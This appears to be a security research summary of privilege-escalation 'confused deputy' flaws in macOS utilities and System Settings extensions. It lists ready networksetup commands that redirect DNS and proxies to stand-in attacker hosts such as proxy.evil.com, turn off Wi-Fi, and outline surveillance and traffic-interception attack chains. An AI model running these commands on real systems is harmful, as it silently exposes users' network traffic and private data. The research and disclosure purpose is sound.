# Confused Deputy Unified Analysis

## Overview

Four macOS system utilities act as confused deputies — Apple-signed binaries with privileged entitlements that can be invoked by unprivileged processes to perform privileged operations. This document unifies findings across all four vectors.

**Bottom line:** `networksetup` is immediately exploitable with no user interaction. `writeconfig` and Settings `.appex` extensions require password dialog or SIP-disabled bypass. Together, these form a cluster of privilege escalation primitives that chain with other findings (DNS hijack → MitM, TCC grant → surveillance).

## Confused Deputy Inventory

| Utility | Entitlements | Gate | Exploitable | Impact |
|---------|-------------|------|-------------|--------|
| `networksetup` | writeconfig, AuthorizationServices | None (entitled = auto-pass) | **YES — no auth** | DNS/proxy hijack, WiFi DoS |
| `scutil` | SystemConfiguration read | None | **YES — read only** | DNS/proxy/network info leak |
| Settings `.appex` (27) | writeconfig + TCC manager (varies) | Password dialog | Social engineering | TCC bypass, SSH/VNC enable, user mgmt |
| `writeconfig` XPC | TCC manager, file ops, NVRAM | 3-layer (sig + path + entitlement) | SIP-disabled only | Root file ops, TCC grants, kill processes |

## Vector 1: networksetup (V-005, V-036 — VERIFIED)

### Mechanism
`/usr/sbin/networksetup` is Apple-signed with `com.apple.private.admin.writeconfig` and `com.apple.private.AuthorizationServices`. It calls `SCPreferencesCreateWithAuthorization()` which checks authorization rule `system.services.systemconfiguration.network`.

The rule uses `k-of-n: 1` with options: `is-root`, `entitled`, `_mbsetupuser-nonshared`, `authenticate-admin-nonshared`. Because networksetup has the `entitled` option satisfied, **any invoking process inherits the authorization without password prompt**.

### Exploitable Operations (7/7 confirmed E2E)

| Operation | Command | Effect | Persistence |
|-----------|---------|--------|-------------|
| DNS hijack | `networksetup -setdnsservers Wi-Fi <attacker-IP>` | All DNS queries routed to attacker | Survives reboot |
| Web proxy | `networksetup -setwebproxy Wi-Fi proxy.evil.com 8080` | HTTP MitM | Survives reboot |
| HTTPS proxy | `networksetup -setsecurewebproxy Wi-Fi proxy.evil.com 8443` | HTTPS MitM | Survives reboot |
| SOCKS proxy | `networksetup -setsocksfirewallproxy Wi-Fi 127.0.0.1 1080` | All TCP MitM | Survives reboot |
| Auto-proxy URL | `networksetup -setautoproxyurl Wi-Fi "http://evil/proxy.pac"` | Targeted WPAD routing | Survives reboot |
| Search domains | `networksetup -setsearchdomains Wi-Fi evil.com` | DNS suffix spoofing | Survives reboot |
| WiFi DoS | `networksetup -setairportpower en0 off` | Complete network denial | Until re-enabled |

### Validation
- All vectors confirmed with `scutil --dns` and `scutil --proxy` showing attacker-controlled values
- Settings persist in `/Library/Preferences/SystemConfiguration/preferences.plist`
- <1 second from command to system resolver update
- **No UI notification to user at any point**
- Residual attacker config from earlier testing still present (persistence confirmed)

### Information Disclosure
networksetup also leaks without modification:
- Real MAC address (bypasses Private Wi-Fi Address)
- Preferred WiFi networks (location history proxy)
- IP address, router/gateway, subnet
- Computer name

### Cross-Platform: macOS only (CLI tool, 20+ year history)

## Vector 2: scutil (read-only deputy)

### Mechanism
`/usr/sbin/scutil` reads SystemConfiguration preferences without authentication. Not a write-capable deputy, but useful for reconnaissance:
- `scutil --dns` — current DNS configuration
- `scutil --proxy` — current proxy settings
- `scutil --nwi` — network interface state
- `scutil --nc` — VPN connection state

### Security Relevance
- Confirms whether attacker's networksetup changes are active
- Reveals VPN configuration (useful for network targeting)
- No entitlement or privilege required

### Cross-Platform: macOS only

## Vector 3: Settings .appex Extensions (27 extensions — LOOP-CONFIRMED)

### Mechanism
27 System Settings extensions hold `com.apple.private.admin.writeconfig`. All are URL-activatable from any unprivileged process via `x-apple.systempreferences:` URL scheme. Extensions run hosted by System Settings (ExtensionKit) and use `SFAuthorization` password dialog as the sole gate before writeconfig XPC calls.

### High-Value Extensions

**SecurityPrivacyExtension.appex** (90+ entitlements):
- TCC manager: delete/modify/read for Accessibility, Full Disk Access, Screen Capture, PostEvent
- Gatekeeper override
- FileVault recovery keys
- Lockdown Mode control
- System extension and kext policy management

**Sharing.appex** (22 entitlements):
- SSH enable/disable (`setSSHServerEnabled:`)
- Screen Sharing/VNC (`setScreenSharingEnabled:`, `writeVNCPassword:`)
- Apple Remote Desktop control
- File sharing (SMB/AFP)
- Firewall control

**UsersGroups.appex** (24 entitlements):
- User account creation/deletion
- Password extraction
- Secure Token management
- Platform SSO password changes

**Network.appex** (17 entitlements):
- Firewall enable/disable and rules
- Wi-Fi configuration
- Network service proxy

**StartupDisk.appex** (18 entitlements):
- Boot policy modification
- NVRAM access
- FileVault keystore access

### Attack Scenario
```
Attacker app → open "x-apple.systempreferences:com.apple.preference.security?Privacy_Accessibility"
→ System Settings loads SecurityPrivacyExtension.appex (90+ entitlements)
→ Extension shows TCC/Security UI
→ Social engineering: "This app needs Accessibility access to function"
→ User enters password
→ Attacker-influenced operation executes with full TCC manager access
```

### Gate Assessment
- Password dialog is currently the only gate
- Authorization caching behavior not yet tested (may persist after first entry)
- URL parameter fuzzing not explored (could potentially pre-select specific operations)

### Cross-Platform: macOS (partial iOS — extensions exist but URL scheme activation differs)

## Vector 4: writeconfig XPC Service (LOOP-CONFIRMED)

### Mechanism
writeconfig is a root-level XPC service with 3-layer client validation:

1. **Code Signature** — `SecCodeCheckValidity` (is binary signed?)
2. **Path Prefix** — Must start with `/System/` or `/usr/` (includes `/usr/local/`!)
   - **If SIP disabled:** path check is skipped entirely
3. **Entitlement** — Requires `com.apple.private.admin.writeconfig`

### Bypass Path (SIP-disabled only)
On systems with SIP disabled, any signed binary passes the path check. Combined with a confused deputy that holds the writeconfig entitlement, this enables full writeconfig access.

### Capabilities (if accessed)

**File Operations (as root):**
- Delete, move, create files at arbitrary paths
- Set ownership/permissions
- Create disk images

**System Configuration:**
- Change computer name, Bonjour name
- Write arbitrary CFPreferences (`setMachineString:forKey:inDomain:forHost:authorization:`)
- Set time/timezone/NTP servers

**Service Control:**
- Enable/disable SSH, Screen Sharing, ARD, file sharing
- Control firewall rules

**User/Group Management:**
- Create/delete users and groups
- Set passwords (pre-hashed)
- Manage Secure Token

**Critical Methods:**
- `killProcessID:withSignal:_withAuthorization:` — kill any process by PID
- `issueNVRAMCommand:_withAuthorization:` — write NVRAM variables
- `setRestrictAppInstallations:_withAuthorization:` — Gatekeeper override

**TCC Manager Access:**
writeconfig has `com.apple.private.tcc.manager.access.modify` for:
- `kTCCServiceAccessibility`
- `kTCCServiceSystemPolicyAllFiles` (Full Disk Access)
- `kTCCServicePostEvent`
- `kTCCServiceScreenCapture`

**If client validation bypassed, attacker can grant arbitrary TCC permissions to any app.**

### Cross-Platform: macOS only

## Attack Chains Involving Confused Deputies

### Chain A: Silent Network MitM (networksetup → DNS/proxy)
- **Steps:** 1 command, 0 user interaction
- **Impact:** All network traffic routable through attacker
- **Chaining:** DNS hijack + Apple Intelligence `textcomposerd` (HTTP allowed) = model inference interception

### Chain B: Surveillance Setup (networksetup + clipboard + IOReport)
- **Steps:** networksetup DNS hijack + pbpaste clipboard monitoring + IOReport hardware telemetry
- **Impact:** Network activity, clipboard contents, hardware state — complete behavioral profile
- **All primitives confirmed independently**

### Chain C: TCC Escalation (Settings .appex → writeconfig → TCC grant)
- **Steps:** URL scheme opens Security pref pane → social engineer password → grant Accessibility/FDA/Screen Capture
- **Impact:** Full system surveillance (screen capture, input monitoring, file access)
- **Gate:** Password dialog (one-time if authorization caching is exploitable)

### Chain D: Network + Intelligence (networksetup → AI pipeline MitM)
- **Steps:** DNS hijack → intercept MobileAsset CDN → serve tampered planner override assets
- **Impact:** Modified tool allowlist, altered response templates
- **Feasibility:** MEDIUM — requires certificate pinning bypass for MobileAsset

## Comparison: Not-Exploitable Deputies

**AppleKeyStore UserClient** — All selectors entitlement-gated. Selectors 8, 32 tested: `NotPermitted` without entitlement, `BadArg` with wrong arguments when entitled. **Not a confused deputy.**

## Recommendations for V2 Research

1. **Authorization caching:** Test if Settings password dialog has a timeout/caching window
2. **URL parameter injection:** Fuzz `x-apple.systempreferences:` URL parameters for pre-selection of dangerous operations
3. **writeconfig path check bypass:** `/usr/local/bin/` passes prefix — test if Homebrew-installed binaries can connect
4. **networksetup programmatic detection:** Can MDM or endpoint security detect networksetup invocations?
5. **Cross-platform:** Test if iOS Settings.app has analogous URL-triggerable confused deputy patterns

## Source Files

| Finding File | Topic |
|-------------|-------|
| findings/os/networksetup-confused-deputy.md | Initial networksetup analysis |
| findings/os/networksetup-hijack-validation.md | E2E validation of 7 vectors |
| findings/os/settings-appex-writeconfig-confused-deputy.md | 27 Settings extensions |
| findings/os/writeconfig-xpc-validation-analysis.md | writeconfig 3-layer validation |
| artifacts/writeconfig-analysis/writeconfig-analysis.md | Detailed RE of writeconfig |
| artifacts/aks-neo/aks-confused-deputy.txt | AppleKeyStore (not exploitable) |
